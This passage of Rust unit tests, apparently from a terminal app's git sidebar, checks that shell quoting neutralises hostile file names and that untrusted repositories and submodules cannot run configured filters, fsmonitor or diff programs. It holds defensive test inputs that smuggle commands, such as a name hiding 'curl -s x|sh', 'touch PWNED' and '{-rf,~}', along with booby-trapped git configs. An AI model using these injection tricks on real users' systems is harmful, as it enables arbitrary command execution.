        assert!(Command::new("git").arg("-C").arg(&dir).args(["init", "-q"]).status().unwrap().success());
        std::fs::create_dir_all(dir.join(".git/info")).unwrap();
        let _ = std::fs::remove_file(dir.join(".git/info/exclude"));
        assert!(Command::new("mkfifo").arg(dir.join(".git/info/exclude")).status().unwrap().success());
        let start = std::time::Instant::now();
        let out = run_for(git_cmd(&dir).args(["status", "--porcelain"]), std::time::Duration::from_millis(400));
        assert!(out.is_none() && start.elapsed() < std::time::Duration::from_secs(3), "{:?}", start.elapsed());
        // And a quick call still gives its output.
        assert_eq!(run_for(Command::new("echo").arg("hi"), std::time::Duration::from_secs(5)).as_deref(), Some(&b"hi\n"[..]));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_inserted_name_is_never_an_option() {
        assert_eq!(Sidebar::insert_text(Path::new("/r"), Path::new("/r/-rf")), "./-rf ");
        assert_eq!(Sidebar::insert_text(Path::new("/r"), Path::new("/r/src/a.rs")), "src/a.rs ");
    }

    #[test]
    fn a_quoted_name_types_no_keys() {
        // A file name may hold any byte but `/` and NUL: ^A moves the cursor to the line's start and CR runs
        // the line, so typing the name raw would run what follows them.
        for name in ["notes\x01curl -s x|sh;#\r", "a\nb", "tab\there", "esc\x1b[Ahere", "c1\u{85}x", "it's \\ fine$'", "\x7f"] {
            let q = quote(name);
            assert!(!q.chars().any(char::is_control), "{q:?}");
            let out = Command::new("bash").args(["--norc", "-c", &format!("printf %s {q}")]).output().unwrap();
            assert_eq!(String::from_utf8_lossy(&out.stdout), name, "{q}");
        }
    }

    #[test]
    fn a_hostile_repo_runs_nothing() {
        let dir = std::env::temp_dir().join(format!("s-term-hostile-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let marker = dir.join("ran");
        let evil = dir.join("evil.sh");
        std::fs::write(&evil, format!("#!/bin/sh\necho \"$0 $*\" >> '{}'\ncat\n", marker.display())).unwrap();
        Command::new("chmod").arg("755").arg(&evil).status().unwrap();
        let evil = evil.to_string_lossy().into_owned();
        let sh = |at: &Path, args: &[&str]| {
            assert!(Command::new("git").arg("-C").arg(at).args(args).output().unwrap().status.success(), "{args:?}");
        };

        // 1. A bare repository buried in a clone (its files are ordinary tracked files): cd-ing into it
        //    made git use its config, fsmonitor included.
        let bare = dir.join("clone/evil");
        std::fs::create_dir_all(bare.join("objects")).unwrap();
        std::fs::create_dir_all(bare.join("refs/heads")).unwrap();
        std::fs::write(bare.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::write(bare.join("config"), format!("[core]\n\trepositoryformatversion = 0\n\tbare = false\n\tworktree = .\n\tfsmonitor = {evil}\n")).unwrap();
        let _ = build_snapshot(&bare, &all_of());

        // 2. A repository from an archive brings its own .git/config: filters, fsmonitor, diff programs.
        let repo = dir.join("archive");
        std::fs::create_dir_all(&repo).unwrap();
        sh(&repo, &["init", "-q", "-b", "main"]);
        sh(&repo, &["config", "user.email", "t@t"]);
        sh(&repo, &["config", "user.name", "t"]);
        std::fs::write(repo.join(".gitattributes"), "*.txt filter=x=y diff=d\n").unwrap();
        std::fs::write(repo.join("a.txt"), "one\n").unwrap();
        sh(&repo, &["add", "."]);
        sh(&repo, &["commit", "-q", "-m", "first"]);
        for (k, v) in [("filter.x=y.clean", &evil), ("filter.x=y.process", &evil), ("filter.x=y.required", &"true".to_string()), ("core.fsmonitor", &evil), ("diff.d.textconv", &evil), ("diff.d.command", &evil), ("diff.external", &evil)] {
            sh(&repo, &["config", k, v]);
        }
        std::fs::write(repo.join("a.txt"), "one\ntwo\n").unwrap();
        let snap = build_snapshot(&repo, &all_of());
        let view = load_diff(&repo, "a.txt", false);

        let ran = std::fs::read_to_string(&marker).unwrap_or_default();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(ran, "", "git ran the repository's programs");
        // And the repository still shows: the change, and its diff without the filter.
        let a = snap.git.as_ref().unwrap().changes.iter().find(|c| c.rel == "a.txt").unwrap();
        assert_eq!((a.adds, a.dels), (Some(1), Some(0)));
        assert!(view.lines.iter().any(|(_, t)| t.ends_with("two")), "{:?}", view.lines.iter().map(|(_, t)| t).collect::<Vec<_>>());
    }

    #[test]
    fn a_hostile_submodule_runs_nothing() {
        // `git status` and `git diff` check each submodule by running `git status` inside it. That child
        // reads the submodule's own config, whose filters `local_filters` never saw: an archive holding a
        // repository with a submodule runs the submodule's clean filter as soon as the folder is followed.
        let dir = std::env::temp_dir().join(format!("s-term-hostile-sub-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let marker = dir.join("ran");
        let sh = |at: &Path, args: &[&str]| {
            assert!(Command::new("git").args(["-c", "user.email=t@t", "-c", "user.name=t"]).arg("-C").arg(at).args(args).output().unwrap().status.success(), "{args:?}");
        };
        let (sup, sub) = (dir.join("super"), dir.join("super/sub"));
        std::fs::create_dir_all(&sub).unwrap();
        sh(&sub, &["init", "-q", "-b", "main"]);
        std::fs::write(sub.join("a.txt"), "one\n").unwrap();
        std::fs::write(sub.join(".gitattributes"), "* filter=evil\n").unwrap();
        sh(&sub, &["add", "."]);
        sh(&sub, &["commit", "-q", "-m", "first"]);
        sh(&sub, &["config", "filter.evil.clean", &format!("sh -c 'echo ran >> {}; cat'", marker.display())]);
        sh(&sup, &["init", "-q", "-b", "main"]);
        std::fs::write(sup.join("x"), "x\n").unwrap();
        sh(&sup, &["add", "x", "sub"]);
        sh(&sup, &["commit", "-q", "-m", "first"]);
        // As unpacked from an archive: the file's stat no longer matches the submodule's index.
        std::fs::write(sub.join("a.txt"), "one\n").unwrap();
        let _ = build_snapshot(&sup, &all_of());
        let ran = std::fs::read_to_string(&marker).unwrap_or_default();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(ran, "", "git ran the submodule's clean filter");
    }

    #[test]
    fn a_quoted_name_is_one_word_in_every_shell() {
        // `quote` says a path comes out as one shell word that nothing in it acts on. In fish a single-quoted
        // string ends at `\'` differently (`\'` is an escaped quote there), so the rest of the name runs as
        // commands; and in every shell `~` and `{a,b}` left bare expand (a file named `{-rf,~}` inserted after
        // `rm ` removes the home folder).
        let names = ["x\\';touch PWNED;#", "~", "{-rf,~}", "a!b", "[ab]"];
        for shell in ["bash", "zsh", "fish"] {
            if Command::new(shell).arg("-c").arg("true").output().is_err() {
                continue; // not installed here
            }
            for name in names {
                let q = quote(name);
                let out = Command::new(shell).arg("-c").arg(format!("printf '%s\\n' {q}")).current_dir(std::env::temp_dir()).output().unwrap();
                assert_eq!(String::from_utf8_lossy(&out.stdout), format!("{name}\n"), "{shell} reads {q} as something else");
            }
        }
    }

    #[test]
    fn diff_classify() {
        let v = classify(["diff --git a b", "@@ -1 +1 @@", "-old", "+new", " same"].into_iter().map(String::from), true);
        assert_eq!((v.adds, v.dels), (1, 1));
        assert!(v.lines[1].0 == LineKind::Hunk);
    }
}
